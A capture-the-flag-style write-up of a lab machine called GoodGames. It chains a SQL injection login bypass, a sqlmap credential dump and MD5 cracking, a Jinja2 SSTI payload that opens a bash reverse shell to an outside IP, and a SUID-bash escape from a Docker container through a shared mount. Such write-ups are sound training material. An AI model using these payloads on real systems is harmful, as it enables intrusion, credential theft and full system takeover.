# GoodGames

![GoodGames](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux |
| **Difficulty** | Easy |
| **IP** | 10.129.96.71 |
| **Date** | 2026-12-03 |

The only exposed service is a **Flask** web app on port `80`. Its login form is vulnerable to a **SQL injection authentication bypass**, and `sqlmap` dumps the `main.user` table, where the admin's MD5 password hash cracks to **`superadministrator`**. A hidden admin subdomain, `internal-administration.goodgames.htb`, runs a **Jinja2** dashboard whose profile form is affected by **server-side template injection (SSTI)**, giving remote code execution as **root inside a Docker container**. The user flag lives in that container. Escaping to the host relies on the `/home/augustus` directory being shared between container and host: SSH into the host as `augustus` (password reuse), then use the container's root access to drop a **SUID `bash`** into that shared directory and run it on the host for a root shell.

> **Attack path:** SQLi auth bypass → `sqlmap` dump + MD5 crack → admin vhost → Jinja2 SSTI → root in Docker container → SSH as `augustus` on host (password reuse) → SUID `bash` via shared mount → root

## Enumeration

Full TCP SYN scan across all ports:

```bash
nmap -sS -g 53 -p- -T5 10.129.96.71
```

![Full port scan](images/nmap1.jpg)

Only port `80` is open; everything else is filtered. Service and version detection on it:

```bash
nmap -sVC -g 53 -p80 -T5 10.129.96.71
```

![Service scan](images/nmap2.jpg)

| Port | State | Service | Version |
|------|-------|---------|---------|
| 80 | open | HTTP | Werkzeug httpd 2.0.2 (Python 3.9.2) |

The `Werkzeug` server header reveals a **Flask** application, titled *GoodGames | Community and Store*.

### Web (port 80)

The homepage is a gaming community and store front. The page footer points to the virtual host `goodgames.htb`, which is added to `/etc/hosts`:

![Homepage](images/web1.jpg)

```
10.129.96.71   goodgames.htb
```

Directory brute-forcing and subdomain fuzzing with `ffuf` turned up nothing extra, so the attack surface is the login/sign-up form.

## Exploitation / Foothold

### SQL injection authentication bypass

The login form accepts a classic boolean injection in the email field, logging straight in as the first user (admin):

```sql
admin' or '1 = 1'-- -
```

![Logged in as admin](images/authbypasssqli2.jpg)

### Dumping credentials with sqlmap

The successful login request is captured in Burp Suite, saved as `goodgames.req`, and fed to `sqlmap`. The `email` POST parameter is injectable (time-based blind + UNION):

```bash
sqlmap -r goodgames.req --dbs
sqlmap -r goodgames.req -D main --tables
sqlmap -r goodgames.req -D main -T user --columns
```

![sqlmap enumerating the user table](images/sqlmap4.jpg)

The `main.user` table holds `name`, `email`, `id` and `password`. Dumping it yields the admin's MD5 hash.

### Cracking the hash

```bash
hashid 2b22337f218b2d82dfc3b6f77e7cb8ec        # Raw-MD5
echo -n "admin:2b22337f218b2d82dfc3b6f77e7cb8ec" > adminhash.txt
john --format=Raw-MD5 adminhash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

![Cracking the admin hash](images/crackinghash.jpg)

The password cracks to **`superadministrator`**.

### Hidden admin subdomain + SSTI

Inside the logged-in app, the **gear icon** redirects to a new host, `http://internal-administration.goodgames.htb/`, which is added to `/etc/hosts`. It presents a **Flask Volt Dashboard** login that accepts `admin:superadministrator`:

![Internal administration login](images/internal-login.jpg)

The dashboard's **Settings → Full Name** field renders user input through Jinja2. Submitting `{{2*1}}` and saving displays the admin name as `2`, confirming **server-side template injection**. A base64-encoded reverse shell is then delivered through the template, using `${IFS}` to bypass spaces:

```bash
# base64-encode the reverse shell
echo -ne 'bash -i >& /dev/tcp/10.10.15.251/9999 0>&1' | base64
# payload placed in the Full Name field:
{{config.__class__.__init__.__globals__['os'].popen('echo${IFS}<base64>=${IFS}|base64${IFS}-d|bash').read()}}
```

With a listener running, saving the profile triggers the shell:

```bash
nc -lvp 9999
```

![SSTI reverse shell as root in the container](images/gettingshell.jpg)

The shell lands as **root**, but the hostname (`3a453ab39d3d`) shows this is a **Docker container**, not the host. After stabilizing the shell, the user flag is readable:

```bash
cat /home/augustus/user.txt
```

![User flag](images/user-flag.jpg)

## Privilege Escalation

### Pivoting to the host

The root flag is not in the container. The container's network points to a neighboring host at `172.19.0.1`. Using **ligolo-ng** to tunnel into that internal subnet, a scan shows SSH open on the host:

```bash
nmap -sS --open -Pn -p- 172.19.0.1
```

![Pivot scan of the host](images/nmap3.jpg)

The `superadministrator` password is reused for the `augustus` account, giving SSH access to the real host:

```bash
ssh augustus@172.19.0.1
```

![SSH as augustus on the host](images/ssh_augustus.jpg)

### SUID bash via the shared home directory

`/home/augustus` is **bind-mounted** into the container, so files are shared between the two systems — and the container runs as root. The escalation abuses this:

1. **On the host (as `augustus`)** — copy the user's own shell into the shared home:

   ```bash
   cp /bin/bash /home/augustus/bash
   ```

2. **In the container (as root)** — the same file is visible under `/home/augustus`; take ownership, set it root-owned and add the SUID bit:

   ```bash
   chown root:root /home/augustus/bash
   chmod 4755 /home/augustus/bash
   ```

3. **Back on the host (as `augustus`)** — run the SUID binary with `-p` to keep the elevated privileges:

   ```bash
   ./bash -p
   ```

The shell is now `root` on the host:

```bash
cat /root/root.txt
```

![Root flag](images/root-flag.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/augustus/user.txt` (inside the container) |
| Root | `/root/root.txt` (on the host) |

> Flag values are not published.

## Conclusion & Lessons Learned

- **Chained web bugs lead to RCE:** a SQLi auth bypass leaked a crackable password, which unlocked a hidden admin panel, whose SSTI gave code execution. Each flaw was limited alone but devastating in sequence.
- **Password reuse bridges boundaries:** the same `superadministrator` password cracked from the database also worked for the host's `augustus` SSH account, turning a contained foothold into host access.
- **Container isolation depends on the mounts:** running the container as root and bind-mounting a host directory into it broke the isolation. A root process in the container could plant a SUID binary that the host user then executed as root. Mount host paths read-only and avoid running containers as root.
- **Version banners are free recon:** the `Werkzeug` header immediately identified the stack as Flask, pointing straight at template-injection as a likely vector.
